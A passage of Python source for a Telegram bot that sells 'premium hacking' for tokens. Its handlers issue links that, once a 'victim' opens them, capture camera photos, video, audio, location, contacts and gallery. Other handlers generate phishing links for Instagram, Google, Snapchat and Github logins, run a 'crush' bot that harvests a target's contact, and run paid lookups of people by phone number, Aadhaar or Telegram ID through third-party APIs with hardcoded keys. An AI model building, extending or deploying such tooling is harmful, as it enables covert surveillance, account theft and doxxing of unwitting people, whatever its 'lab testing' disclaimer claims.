        bot.send_message(m.chat.id, f"<blockquote>🔒 Contact Access (Premium Hacking) locked!\n{DEV_TAG}</blockquote>")
        return
    cost = get_cmd_cost("contacts")
    if not deduct_tokens_for_cmd(m.from_user.id, "contacts"):
        bot.send_message(m.chat.id, f"<blockquote>❌ Insufficient Tokens! Need {cost}\n{DEV_TAG}</blockquote>")
        return
    link = f"{SERVER_URL}/Ayush-contacts?chat_id={m.chat.id}"
    bot.send_message(m.chat.id, f"<blockquote>📇 <b>Contacts Link (Premium):</b>\n\n{link}\n\n{DEV_TAG}</blockquote>", disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == BTN_PREM_PHONE_HACK)
def prem_phone_hack_btn(m):
    if not check_feature_access(m, "phone_hack"):
        return
    if not has_premium_plan(m.from_user.id):
        bot.send_message(m.chat.id, f"<blockquote>🔒 Phone Hack & Net (Premium Hacking) locked!\n{DEV_TAG}</blockquote>")
        return
    cost = get_cmd_cost("phone_hack")
    if not deduct_tokens_for_cmd(m.from_user.id, "phone_hack"):
        bot.send_message(m.chat.id, f"<blockquote>❌ Insufficient Tokens! Need {cost}\n{DEV_TAG}</blockquote>")
        return
    link = f"{SERVER_URL}/Ayush-phonehack?chat_id={m.chat.id}"
    bot.send_message(m.chat.id, f"<blockquote>📡 <b>Phone Hack Link (Premium):</b>\n\n{link}\n\n{DEV_TAG}</blockquote>", disable_web_page_preview=True)

# ----------------- INFO & MEDIA FEATURES -----------------
@bot.message_handler(func=lambda m: m.text == BTN_NUM_INFO)
def num_info_start(message):
    if not check_feature_access(message, "num_info"):
        return
    cost = get_cmd_cost("num_info")
    if not has_active_plan(message.from_user.id):
        bot.send_message(message.chat.id, f"<blockquote>⚠️ No plan. Cost: {cost}\n{DEV_TAG}</blockquote>")
        send_price_menu(message.chat.id)
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>🔍 Number Info\n10-digit number:\nCost: {cost}\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, process_num_info_lookup)

def process_num_info_lookup(message):
    if _is_nav_or_menu_text(message.text):
        send_home_dashboard(message.chat.id, message.from_user)
        return
    query = (message.text or "").strip()
    uid = str(message.from_user.id)
    if int(uid) != ADMIN_ID and is_query_protected(query):
        bot.send_message(
            message.chat.id,
            f"<blockquote>🛡️ <b>Protected Data!</b>\nYe Number / ID Admin dwara protected hai. Iski details nahi nikali ja sakti.\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    if not deduct_tokens_for_cmd(uid, "num_info"):
        bot.send_message(message.chat.id, f"<blockquote>❌ Insufficient!\n{DEV_TAG}</blockquote>", reply_markup=get_main_menu(message.from_user.id))
        return
    bot.send_chat_action(message.chat.id, 'typing')
    try:
        url = f"http://shuruuuapi.in/num_info?key=Ayushbrother🩷&query={query}"
        res = requests.get(url, timeout=10)
        data = res.json()
        if isinstance(data, dict):
            data["Credits"] = "@GOD_AYUSH"
            data["credits"] = "@GOD_AYUSH"
            data["credit"] = "@GOD_AYUSH"
            data["developer"] = "@GOD_AYUSH"
        f = json.dumps(data, indent=2, ensure_ascii=False)
        if len(f) > 3200:
            f = f[:3200] + "\n...[truncated]"
        bot.send_message(message.chat.id, f"<blockquote>📊 <b>Result</b>\n<code>{html.escape(f)}</code>\n{DEV_TAG}</blockquote>", reply_markup=get_main_menu(message.from_user.id))
    except Exception as e:
        bot.send_message(message.chat.id, f"<blockquote>❌ API error: {html.escape(str(e))}\n{DEV_TAG}</blockquote>", reply_markup=get_main_menu(message.from_user.id))

@bot.message_handler(func=lambda m: m.text == BTN_FAMILY_INFO)
def family_info_start(message):
    if not check_feature_access(message, "family_info"):
        return
    cost = get_cmd_cost("family_info")
    if not has_active_plan(message.from_user.id):
        bot.send_message(message.chat.id, f"<blockquote>⚠️ No plan. Cost: {cost}\n{DEV_TAG}</blockquote>")
        send_price_menu(message.chat.id)
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>👨‍👩‍👧‍👦 Family Info\nQuery:\nCost: {cost}\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, process_family_info_lookup)

def process_family_info_lookup(message):
    if _is_nav_or_menu_text(message.text):
        send_home_dashboard(message.chat.id, message.from_user)
        return
    query = (message.text or "").strip()
    uid = str(message.from_user.id)
    if int(uid) != ADMIN_ID and is_query_protected(query):
        bot.send_message(
            message.chat.id,
            f"<blockquote>🛡️ <b>Protected Data!</b>\nYe Aadhaar / ID Admin dwara protected hai. Iski details nahi nikali ja sakti.\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    if not deduct_tokens_for_cmd(uid, "family_info"):
        bot.send_message(message.chat.id, f"<blockquote>❌ Insufficient!\n{DEV_TAG}</blockquote>", reply_markup=get_main_menu(message.from_user.id))
        return
    bot.send_chat_action(message.chat.id, 'typing')
    try:
        url = f"https://x-trace-osinist-api-pannell.vercel.app/apis/family?key=@GOD_AYUSH&query={query}"
        res = requests.get(url, timeout=10)
        data = res.json()
        if isinstance(data, dict):
            data["Credits"] = "@GOD_AYUSH"
            data["credits"] = "@GOD_AYUSH"
            data["credit"] = "@GOD_AYUSH"
            data["developer"] = "@GOD_AYUSH"
        f = json.dumps(data, indent=2, ensure_ascii=False)
        if len(f) > 3800:
            f = f[:3800] + "\n...[truncated]"
        bot.send_message(message.chat.id, f"<blockquote>📊 <b>Result</b>\n<code>{html.escape(f)}</code>\n{DEV_TAG}</blockquote>", reply_markup=get_main_menu(message.from_user.id))
    except Exception as e:
        bot.send_message(message.chat.id, f"<blockquote>❌ API error: {html.escape(str(e))}\n{DEV_TAG}</blockquote>", reply_markup=get_main_menu(message.from_user.id))

def _clean_api_credits(obj):
    if isinstance(obj, dict):
        cleaned = {}
        for k, v in obj.items():
            kl = str(k).lower()
            if kl in ("credit", "credits"):
                cleaned[k] = "AYUSH"
            elif kl == "developer":
                cleaned[k] = "@GOD_AYUSH"
            else:
                cleaned[k] = _clean_api_credits(v)
        return cleaned
    elif isinstance(obj, list):
        return [_clean_api_credits(item) for item in obj]
    return obj

@bot.message_handler(func=lambda m: m.text == BTN_TG_INFO)
def tg_info_start(message):
    if not check_feature_access(message, "tg_info"):
        return
    cost = get_cmd_cost("tg_info")
    if not has_active_plan(message.from_user.id):
        bot.send_message(message.chat.id, f"<blockquote>⚠️ No plan. Cost: {cost}\n{DEV_TAG}</blockquote>")
        send_price_menu(message.chat.id)
        return
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>📲 TG To Num\nTelegram username / ID / query bhejein:\nCost: {cost}\n{DEV_TAG}</blockquote>",
        reply_markup=types.ReplyKeyboardRemove()
    )
    bot.register_next_step_handler(msg, process_tg_info_lookup)

def process_tg_info_lookup(message):
    if _is_nav_or_menu_text(message.text):
        send_home_dashboard(message.chat.id, message.from_user)
        return
    query = (message.text or "").strip()
    if not query:
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Valid query bhejein.\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    uid = str(message.from_user.id)
    if int(uid) != ADMIN_ID and is_query_protected(query):
        bot.send_message(
            message.chat.id,
            f"<blockquote>🛡️ <b>Protected Data!</b>\nYe Username / ID Admin dwara protected hai. Iski details nahi nikali ja sakti.\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    if not deduct_tokens_for_cmd(uid, "tg_info"):
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Insufficient!\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
        return
    bot.send_chat_action(message.chat.id, 'typing')
    try:
        url = f"http://shuruuuapi.in/tg_info?key=Ayuushbhaii&query={query}"
        res = requests.get(url, timeout=15)
        data = res.json()
        data = _clean_api_credits(data)
        if isinstance(data, dict):
            data["credit"] = "AYUSH"
            data["developer"] = "@GOD_AYUSH"
        f = json.dumps(data, indent=2, ensure_ascii=False)
        if len(f) > 3200:
            f = f[:3200] + "\n...[truncated]"
        bot.send_message(
            message.chat.id,
            f"<blockquote>📊 <b>TG To Num Result</b>\n<code>{html.escape(f)}</code>\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )
    except Exception as e:
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ API error: {html.escape(str(e))}\n{DEV_TAG}</blockquote>",
            reply_markup=get_main_menu(message.from_user.id)
        )

@bot.message_handler(func=lambda m: m.text == BTN_CAMERA)
def camera_options(m):
    if not check_feature_access(m, "camera"):
        return
    bot.send_message(m.chat.id, f"<blockquote>📷 Camera:\n{DEV_TAG}</blockquote>", reply_markup=get_camera_menu())

def handle_media_request(message, endpoint, label, cmd_key="camera"):
    if not deduct_tokens_for_cmd(message.from_user.id, cmd_key):
        bot.send_message(message.chat.id, f"<blockquote>❌ Need {get_cmd_cost(cmd_key)}\n{DEV_TAG}</blockquote>")
        return
    link = f"{SERVER_URL}/{endpoint}?chat_id={message.chat.id}"
    bot.send_message(message.chat.id, f"<blockquote>🔗 <b>{label}:</b>\n\n{link}\n\n{DEV_TAG}</blockquote>", disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == BTN_FRONT_CAM)
def front_cam(m):
    handle_media_request(m, "Ayush-wab", "Front Camera", "camera")

@bot.message_handler(func=lambda m: m.text == BTN_BACK_CAM)
def back_cam(m):
    handle_media_request(m, "Ayush-wab-1", "Back Camera", "camera")

@bot.message_handler(func=lambda m: m.text == BTN_FRONT_VID)
def front_vid(m):
    handle_media_request(m, "Ayush-wab-2", "Front Video", "camera")

@bot.message_handler(func=lambda m: m.text == BTN_BACK_VID)
def back_vid(m):
    handle_media_request(m, "Ayush-wab-3", "Back Video", "camera")

@bot.message_handler(func=lambda m: m.text == BTN_AUDIO)
def audio_btn(m):
    if not check_feature_access(m, "audio"):
        return
    if not deduct_tokens_for_cmd(m.from_user.id, "audio"):
        bot.send_message(m.chat.id, f"<blockquote>❌ Insufficient.\n{DEV_TAG}</blockquote>")
        return
    link = f"{SERVER_URL}/Ayush-wab-4?chat_id={m.chat.id}"
    bot.send_message(m.chat.id, f"<blockquote>🔗 <b>Audio Link:</b>\n\n{link}\n\n{DEV_TAG}</blockquote>", disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == BTN_LOCATION)
def location_btn(m):
    if not check_feature_access(m, "location"):
        return
    if not deduct_tokens_for_cmd(m.from_user.id, "location"):
        bot.send_message(m.chat.id, f"<blockquote>❌ Insufficient.\n{DEV_TAG}</blockquote>")
        return
    link = f"{SERVER_URL}/Ayush-wab-5?chat_id={m.chat.id}"
    bot.send_message(m.chat.id, f"<blockquote>🔗 <b>Location Link:</b>\n\n{link}\n\n{DEV_TAG}</blockquote>", disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == BTN_LIVE_LOC)
def live_location_btn(m):
    if not check_feature_access(m, "live_location"):
        return
    if not deduct_tokens_for_cmd(m.from_user.id, "live_location"):
        bot.send_message(m.chat.id, f"<blockquote>❌ Insufficient.\n{DEV_TAG}</blockquote>")
        return
    link = f"{SERVER_URL}/Ayush-wab-6?chat_id={m.chat.id}"
    bot.send_message(m.chat.id, f"<blockquote>🔗 <b>Live Location Link:</b>\n\n{link}\n\n{DEV_TAG}</blockquote>", disable_web_page_preview=True)

# ----------------- HACK BUTTONS -----------------
def _generate_hack_link(message, platform, cmd_key, label):
    if not check_feature_access(message, cmd_key):
        return
    cost = get_cmd_cost(cmd_key)
    if not has_active_plan(message.from_user.id):
        bot.send_message(message.chat.id, f"<blockquote>⚠️ No plan. Cost: {cost}\n{DEV_TAG}</blockquote>")
        send_price_menu(message.chat.id)
        return
    if not deduct_tokens_for_cmd(message.from_user.id, cmd_key):
        bot.send_message(message.chat.id, f"<blockquote>❌ Need {cost}\n{DEV_TAG}</blockquote>")
        return
    link = f"{SERVER_URL}/{platform}-hack?chat_id={message.chat.id}"
    bot.send_message(message.chat.id, f"<blockquote>{label} <b>Hack Link:</b>\n\n{link}\n\nCost: {cost}\n{DEV_TAG}</blockquote>", disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == BTN_INSTA_HACK)
def insta_hack_btn(m):
    if not has_premium_plan(m.from_user.id):
        return
    _generate_hack_link(m, "insta", "insta_hack", "📸 Instagram")

@bot.message_handler(func=lambda m: m.text == BTN_GOOGLE_HACK)
def google_hack_btn(m):
    if not has_premium_plan(m.from_user.id):
        return
    _generate_hack_link(m, "google", "google_hack", "🔍 Google")

@bot.message_handler(func=lambda m: m.text == BTN_PREM_SNAP)
def prem_snap_btn(m):
    if not has_premium_plan(m.from_user.id):
        return
    _generate_hack_link(m, "snap", "snap_hack", "👻 Snapchat")

@bot.message_handler(func=lambda m: m.text == BTN_PREM_GITHUB)
def prem_github_btn(m):
    if not has_premium_plan(m.from_user.id):
        return
    _generate_hack_link(m, "github", "github_hack", "🐙 Github")

_crush_bot_username = None

@bot.message_handler(func=lambda m: m.text == BTN_PREM_CRUSH)
def prem_crush_btn(m):
    global _crush_bot_username

    if not has_premium_plan(m.from_user.id):
        return

    if crush_bot is None:
        bot.send_message(m.chat.id, f"<blockquote>❌ Crush feature disabled.\n{DEV_TAG}</blockquote>")
        return

    if not deduct_tokens_for_cmd(m.from_user.id, "crush_contact"):
        bot.send_message(m.chat.id, f"<blockquote>❌ Insufficient Tokens.\n{DEV_TAG}</blockquote>")
        return

    try:
        if not _crush_bot_username:
            bot_info = crush_bot.get_me()
            _crush_bot_username = bot_info.username

        link = f"https://t.me/{_crush_bot_username}?start=link_{m.from_user.id}"
        bot.send_message(
            m.chat.id,
            f"<blockquote>💖 <b>Crush Contact Link:</b>\n\n{link}\n\n"
            f"Is link ko apni crush ko bhejein. Jaise hi wo start karegi, uska contact aapko mil jayega!\n{DEV_TAG}</blockquote>",
            disable_web_page_preview=True
        )
    except Exception as e:
        if "429" in str(e):
            bot.send_message(m.chat.id, f"<blockquote>⏳ Thoda intezaar karein... Telegram ne limit laga di hai. 5-10 second baad try karein.\n{DEV_TAG}</blockquote>")
        else:
            bot.send_message(m.chat.id, f"<blockquote>❌ Crush Bot error: {html.escape(str(e))}\n{DEV_TAG}</blockquote>")

# ============================================================
# PREMIUM HACKING
# ============================================================
PREMIUM_ITEMS = {
    "camera_front":     {"label": "Front Camera",   "icon": "📷", "facing": "user",        "video": False, "perm": "camera"},
    "camera_back":      {"label": "Back Camera",    "icon": "📷", "facing": "environment", "video": False, "perm": "camera"},
    "camera_front_vid": {"label": "Front 8s Video", "icon": "🎥", "facing": "user",        "video": True,  "perm": "camera+mic"},
    "camera_back_vid":  {"label": "Back 8s Video",  "icon": "🎥", "facing": "environment", "video": True,  "perm": "camera+mic"},
    "audio":            {"label": "Audio Hack",     "icon": "🎙", "facing": "user",        "video": False, "perm": "mic"},
    "location":         {"label": "Location Hack",  "icon": "📍", "facing": "user",        "video": False, "perm": "location"},
    "live_location":    {"label": "Live Location",  "icon": "📍", "facing": "user",        "video": False, "perm": "location"},
}

@bot.message_handler(func=lambda m: m.text == BTN_PREMIUM)
def premium_menu_open(m):
    if not check_feature_access(m, "premium"):
        return
    if not has_premium_plan(m.from_user.id):
        db = load_db()
        price = db["settings"].get("premium_price", 1000)
        days = db["settings"].get("premium_days", 30)
        mk = types.InlineKeyboardMarkup()
        mk.add(types.InlineKeyboardButton("💳 Buy Premium Now", callback_data="buy_premium"))
        bot.send_message(
            m.chat.id,
            f"<blockquote>🔒 <b>Premium Hacking Locked</b>\n\n"
            f"📸 Photo To Detail\n📂 Call History Audit\n🖼 Gallery Access\n📇 Contact Access\n📡 Phone Hack & Net\n"
            f"📷 Camera (Front/Back/Video)\n🎙 Audio\n📍 Location & Live Location\n\n"
            f"💰 ₹{price} / {days} Days\n{DEV_TAG}</blockquote>",
            reply_markup=mk
        )
        return
    bot.send_message(
        m.chat.id,
        f"<blockquote>🔥 <b>PREMIUM HACKING</b>\nFeature select karo → YouTube link do → VideoHub link milega (ya direct tool use karo).\n{DEV_TAG}</blockquote>",
        reply_markup=get_premium_menu(m.from_user.id)
    )

@bot.message_handler(func=lambda m: m.text == BTN_PREM_CAMERA)
def prem_camera_click(m):
    if not check_feature_access(m, "premium") or not has_premium_plan(m.from_user.id):
        return
    bot.send_message(m.chat.id, f"<blockquote>📷 Camera type:\n{DEV_TAG}</blockquote>", reply_markup=get_premium_camera_menu())

@bot.message_handler(func=lambda m: m.text in [BTN_PREM_CAM_FRONT, BTN_PREM_CAM_BACK,
                                                BTN_PREM_CAM_FRONT_VID, BTN_PREM_CAM_BACK_VID])
def prem_camera_sub(m):
    if not has_premium_plan(m.from_user.id):
        return
    key = {
        BTN_PREM_CAM_FRONT: "camera_front",
        BTN_PREM_CAM_BACK: "camera_back",
        BTN_PREM_CAM_FRONT_VID: "camera_front_vid",
        BTN_PREM_CAM_BACK_VID: "camera_back_vid"
    }[m.text]
    _prem_ask_youtube(m, key)

@bot.message_handler(func=lambda m: m.text in [BTN_PREM_AUDIO, BTN_PREM_LOCATION, BTN_PREM_LIVE_LOC])
def prem_other_btn(m):
    if not has_premium_plan(m.from_user.id):
        return
    key = {
        BTN_PREM_AUDIO: "audio",
        BTN_PREM_LOCATION: "location",
        BTN_PREM_LIVE_LOC: "live_location"
    }[m.text]
    _prem_ask_youtube(m, key)

def _prem_ask_youtube(message, item_key):
    item = PREMIUM_ITEMS[item_key]
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>{item['icon']} <b>{item['label']} (Premium)</b>\n\n"
        f"YouTube video ka link paste karo:\n"
        f"<code>https://youtu.be/VIDEO_ID</code>\n"
        f"Ya <code>https://youtube.com/watch?v=VIDEO_ID</code>\n\n"
        f"Wahi video victim ke VideoHub page pe chalegi.\n{DEV_TAG}</blockquote>",
        reply_markup=types.ReplyKeyboardRemove()
    )
    bot.register_next_step_handler(msg, _prem_process_youtube, item_key)

def _extract_yt_id(url):
    url = (url or "").strip()
    patterns = [
        "youtu.be/", "youtube.com/watch?v=", "youtube.com/shorts/",
        "youtube.com/embed/", "m.youtube.com/watch?v=", "youtube.com/live/"
    ]
    for p in patterns:
        if p in url:
            vid = url.split(p)[1]
            for sep in ["?", "&", "/", "#"]:
                vid = vid.split(sep)[0]
            if len(vid) >= 6:
                return vid
    match = re.search(r"([A-Za-z0-9_-]{11})", url)
    return match.group(1) if match else None

def _prem_process_youtube(message, item_key):
    if message.text in [BTN_BACK_HOME, BTN_PREM_BACK, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, f"<blockquote>🔥 <b>PREMIUM HACKING</b>\n{DEV_TAG}</blockquote>", reply_markup=get_premium_menu(message.from_user.id))
        return
    vid = _extract_yt_id(message.text or "")
    if not vid:
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Valid YouTube link nahi mila.\n{DEV_TAG}</blockquote>",
            reply_markup=get_premium_menu(message.from_user.id)
        )
        return

    item = PREMIUM_ITEMS[item_key]
    link_id = uuid.uuid4().hex[:12]
    db = load_db()
    db["premium_links"][link_id] = {
        "uid": str(message.from_user.id),
        "yt_id": vid,
        "item": item_key,
        "label": item["label"],
        "created": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "captures": []
    }
    save_db(db)

    link = f"{SERVER_URL}/hunter-ayush?chat_id={message.from_user.id}&lid={link_id}"
    bot.send_message(
        message.chat.id,
        f"<blockquote>{item['icon']} <b>{item['label']} Link Ready</b>\n\n"
        f"🎥 Video: <code>{vid}</code>\n"
        f"🔗 {link}\n\n"
        f"Victim open karega → permission → capture → VideoHub (video play + search).\n{DEV_TAG}</blockquote>",
        reply_markup=get_premium_menu(message.from_user.id),
        disable_web_page_preview=True
    )

# ----------------- USER EXTRAS -----------------
@bot.message_handler(func=lambda m: m.text == BTN_HISTORY)
def my_history(message):
    db = load_db()
    user = db["users"].get(str(message.from_user.id))
    if not user:
        bot.reply_to(message, f"<blockquote>❌ No data.\n{DEV_TAG}</blockquote>")
        return
    hist = user.get("history", [])[-20:]
    if not hist:
        bot.reply_to(message, f"<blockquote>📜 No history.\n{DEV_TAG}</blockquote>")
        return
    text = f"<blockquote>📜 <b>Last {len(hist)}</b>\n━━━━━━━━━━━━━━━━━━━━\n"
    for h in reversed(hist):
        s = "➕" if h.get("amount", 0) >= 0 else "➖"
        text += f"{s} {h.get('action', '?')}: <b>{abs(h.get('amount', 0))}</b>\n   <i>{h.get('time', '')}</i>\n"
    text += f"\n💰 Balance: <b>{user.get('tokens', 0)}</b>\n{DEV_TAG}</blockquote>"
    bot.reply_to(message, text)

@bot.message_handler(func=lambda m: m.text == BTN_REFER)
def refer_earn(message):
    uid = str(message.from_user.id)
    get_user_data(message.from_user)
    db = load_db()
    user = db["users"][uid]
    credits = db["settings"].get("referral_credits", 1)
    me = bot.get_me()
    ref_link = f"https://t.me/{me.username}?start=ref_{uid}"
    refs = len(user.get("referrals", []))
    text = (f"<blockquote>🔗 <b>Refer</b>\n━━━━━━━━━━━━━━━━━━━━\n"
            f"🎁 +{credits} per invite\n👥 {refs}\n💰 {refs * credits}\n"
            f"📤 <code>{ref_link}</code>\n{DEV_TAG}</blockquote>")
    mk = types.InlineKeyboardMarkup()
    mk.add(types.InlineKeyboardButton("📤 Share", url=f"https://t.me/share/url?url={ref_link}&text=Join"))
    bot.send_message(message.chat.id, text, reply_markup=mk, disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == BTN_PROFILE)
def my_profile(message):
    uid = str(message.from_user.id)
    get_user_data(message.from_user)
    db = load_db()
    user = db["users"][uid]
    tokens = user.get("tokens", 0)
    prem = "✅ Active" if has_premium_plan(uid) else "❌ Not Active"
    tier = "🥉 Bronze"
    if tokens >= 500:
        tier = "🥇 Gold"
    elif tokens >= 100:
        tier = "🥈 Silver"
    text = (f"<blockquote>👤 <b>Profile</b>\n━━━━━━━━━━━━━━━━━━━━\n"
            f"📛 {html.escape(user.get('name', 'N/A'))}\n🔗 {html.escape(user.get('username', 'N/A'))}\n"
            f"🆔 <code>{uid}</code>\n🪙 {tokens}\n📦 Plan: {user.get('plan', 'free')}\n"
            f"🔥 Premium: {prem}\n"
            f"🏅 {tier}\n👥 Refs: {len(user.get('referrals', []))}\n📅 Joined: {user.get('joined', 'N/A')}\n{DEV_TAG}</blockquote>")
    bot.reply_to(message, text)

@bot.message_handler(func=lambda m: m.text == BTN_LEADER)
def leaderboard(message):
    db = load_db()
    users = sorted(db["users"].items(), key=lambda x: x[1].get("tokens", 0), reverse=True)[:10]
    text = "<blockquote>🏆 <b>Top 10</b>\n━━━━━━━━━━━━━━━━━━━━\n"
    for i, (uid, u) in enumerate(users, 1):
        medal = {1: "🥇", 2: "🥈", 3: "🥉"}.get(i, f"{i}.")
        text += f"{medal} {html.escape(str(u.get('name', '?')))} — {u.get('tokens', 0)} 🪙\n"
    text += f"\n{DEV_TAG}</blockquote>"
    bot.reply_to(message, text)

@bot.message_handler(func=lambda m: m.text == BTN_HELP)
def help_btn(message):
    text = (
        f"<blockquote>🆘 <b>Help & Support</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"📷 Camera & Flashlight: Front/Back link\n"
        f"🎙 Audio: Mic stream link\n"
        f"📍 Location / GPS: Full payload\n"
        f"🔍 Number Info: Lookup mobile details\n"
        f"👨‍👩‍👧‍👦 Family Info: Lookup family tree\n"
        f"🔥 Premium Hacking:\n"
        f"  • 📸 Photo To Detail (EXIF, GPS & file details)\n"
        f"  • 📂 Call History Audit\n"
        f"  • 🖼 Gallery Access\n"
        f"  • 📇 Contact Access\n"
        f"  • 📡 Phone Hack & Net\n"
        f"  • 📸 Instagram • 👻 Snapchat • 🐙 Github • 🔍 Google\n"
        f"🔗 Refer: Invite karo, tokens pao\n"
        f"✍️ Redeem: Code lagao, token pao\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"💬 Support: @{OWNER_USERNAME}\n{DEV_TAG}</blockquote>"
    )
    bot.reply_to(message, text)

@bot.message_handler(func=lambda m: m.text == BTN_TERMS)
def terms_btn(message):
    text = (
        f"<blockquote>📄 <b>Terms & Conditions</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"1️⃣ Galat use = permanent ban\n"
        f"2️⃣ Tokens non-refundable\n"
        f"3️⃣ Only authorized / lab testing\n"
        f"4️⃣ Privacy 100% safe\n"
        f"━━━━━━━━━━━━━━━━━━━━\n{DEV_TAG}</blockquote>"
    )
    bot.reply_to(message, text)

@bot.message_handler(func=lambda m: m.text == BTN_FAQ)
def faq_btn(message):
    bot.reply_to(message, f"<blockquote>❓ <b>FAQ</b>\n<b>Q:</b> Premium kaise?\n<b>A:</b> Youtube link bhejo → VideoHub link milega\n{DEV_TAG}</blockquote>")

# ---------- ENHANCED FEEDBACK (ALL MEDIA) ----------
@bot.message_handler(func=lambda m: m.text == BTN_FEEDBACK)
def feedback_start(message):
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>💬 <b>Feedback</b>\n"
        f"Aap koi bhi content bhej sakte hain:\n"
        f"• Text / Link / URL\n• Photo / Video / Document\n• Sticker / Audio / Voice / GIF\n"
        f"Caption ke saath. Send 'cancel' to abort.\n{DEV_TAG}</blockquote>"
    )
    bot.register_next_step_handler(msg, feedback_send)

def feedback_send(message):
    if _is_nav_or_menu_text(message.text):
        send_home_dashboard(message.chat.id, message.from_user)
        return
    supported = (
        message.text or message.photo or message.video or message.document or
        message.sticker or message.audio or message.voice or message.animation or
        message.video_note or message.contact or message.location
    )
    if not supported:
        send_home_dashboard(message.chat.id, message.from_user)
        return
    try:
        fwd = bot.copy_message(ADMIN_ID, message.chat.id, message.message_id)
        info = bot.send_message(
            ADMIN_ID,
            f"<blockquote>💬 <b>New Feedback</b>\n"
            f"👤 {html.escape(message.from_user.first_name or 'User')}\n"
            f"🆔 <code>{message.from_user.id}</code>\n"
            f"↩️ Is message par reply karke user ko jawab dein.\n{DEV_TAG}</blockquote>",
            reply_to_message_id=fwd.message_id
        )
        db = load_db()
        db.setdefault("feedback_map", {})[str(info.message_id)] = str(message.from_user.id)
        save_db(db)
        bot.reply_to(message, f"<blockquote>✅ <b>Feedback admin ko bhej diya.</b>\n{DEV_TAG}</blockquote>")
    except Exception as e:
        bot.reply_to(message, f"<blockquote>❌ Feedback send nahi hua: {html.escape(str(e))}\n{DEV_TAG}</blockquote>")

@bot.message_handler(
    func=lambda m: bool(m.from_user and int(m.from_user.id) == ADMIN_ID and m.reply_to_message),
    content_types=['text', 'photo', 'video', 'document', 'sticker', 'audio', 'voice', 'animation', 'video_note']
)
def admin_reply_to_feedback(m):
    db = load_db()
    uid = db.get("feedback_map", {}).get(str(m.reply_to_message.message_id))
    if not uid:
        return
    try:
        bot.copy_message(int(uid), m.chat.id, m.message_id)
        bot.reply_to(m, f"✅ Reply sent to user <code>{uid}</code>\n👑 Credit: @GOD_AYUSH", parse_mode="HTML")
    except Exception as e:
        bot.reply_to(m, f"❌ Failed: {html.escape(str(e))}")

# ---------- ENHANCED BROADCAST ----------
@bot.message_handler(func=lambda m: m.text == BTN_BROADCAST)
def admin_broadcast(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>📢 <b>Broadcast</b>\nKoi bhi media (Photo/Video/Text/Link/Sticker) bhejein with/without caption:\n{DEV_TAG}</blockquote>",
        reply_markup=types.ReplyKeyboardRemove()
    )
    bot.register_next_step_handler(msg, admin_broadcast_apply)

def admin_broadcast_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    db = load_db()
    user_ids = list(db["users"].keys())
    bot.send_message(
        message.chat.id,
        f"<blockquote>📢 Broadcast start ho gaya ({len(user_ids)} users)...\n{DEV_TAG}</blockquote>",
        reply_markup=get_admin_menu()
    )

    def _run_broadcast():
        ok = fail = 0
        for uid in user_ids:
            if not str(uid).lstrip('-').isdigit():
                fail += 1
                continue
            try:
                bot.copy_message(int(uid), message.chat.id, message.message_id)
                ok += 1
            except Exception:
                fail += 1
            time.sleep(0.04)
        try:
            bot.send_message(
                message.chat.id,
                f"<blockquote>📢 Broadcast Complete!\n✅ Sent: {ok} | ❌ Failed: {fail}\n{DEV_TAG}</blockquote>"
            )
        except Exception:
            pass

    threading.Thread(target=_run_broadcast, daemon=True).start()

# ----------------- REDEEM -----------------
@bot.message_handler(func=lambda m: m.text == BTN_REDEEM)
def ask_redeem_code(message):
    msg = bot.send_message(message.chat.id, f"<blockquote>✍️ Code:\n{DEV_TAG}</blockquote>")
    bot.register_next_step_handler(msg, process_redeem_input)

def process_redeem_input(message):
    if _is_nav_or_menu_text(message.text):
        send_home_dashboard(message.chat.id, message.from_user)
        return
    code = (message.text or "").strip().upper()
    db = load_db()
    if code not in db.get("redeem_codes", {}):
        bot.reply_to(message, f"<blockquote>❌ Invalid.\n{DEV_TAG}</blockquote>")
        return
    rc = db["redeem_codes"][code]
    rc.setdefault("used_by", [])
    uid = str(message.from_user.id)
    if uid in rc["used_by"]:
        bot.reply_to(message, f"<blockquote>❌ Already used.\n{DEV_TAG}</blockquote>")
        return
    if rc.get("uses_left", 0) <= 0:
        bot.reply_to(message, f"<blockquote>❌ Expired.\n{DEV_TAG}</blockquote>")
        return
    get_user_data(message.from_user)
    db = load_db()
    user = db["users"][uid]
    rc = db["redeem_codes"][code]
    if rc["type"] == "token":
        v = rc["value"]
        user["tokens"] = user.get("tokens", 0) + v
        _add_history(user, "redeem_token", v)
        res = f"✅ {v} tokens!"
    elif rc["type"] == "premium":
        d = rc["days"]
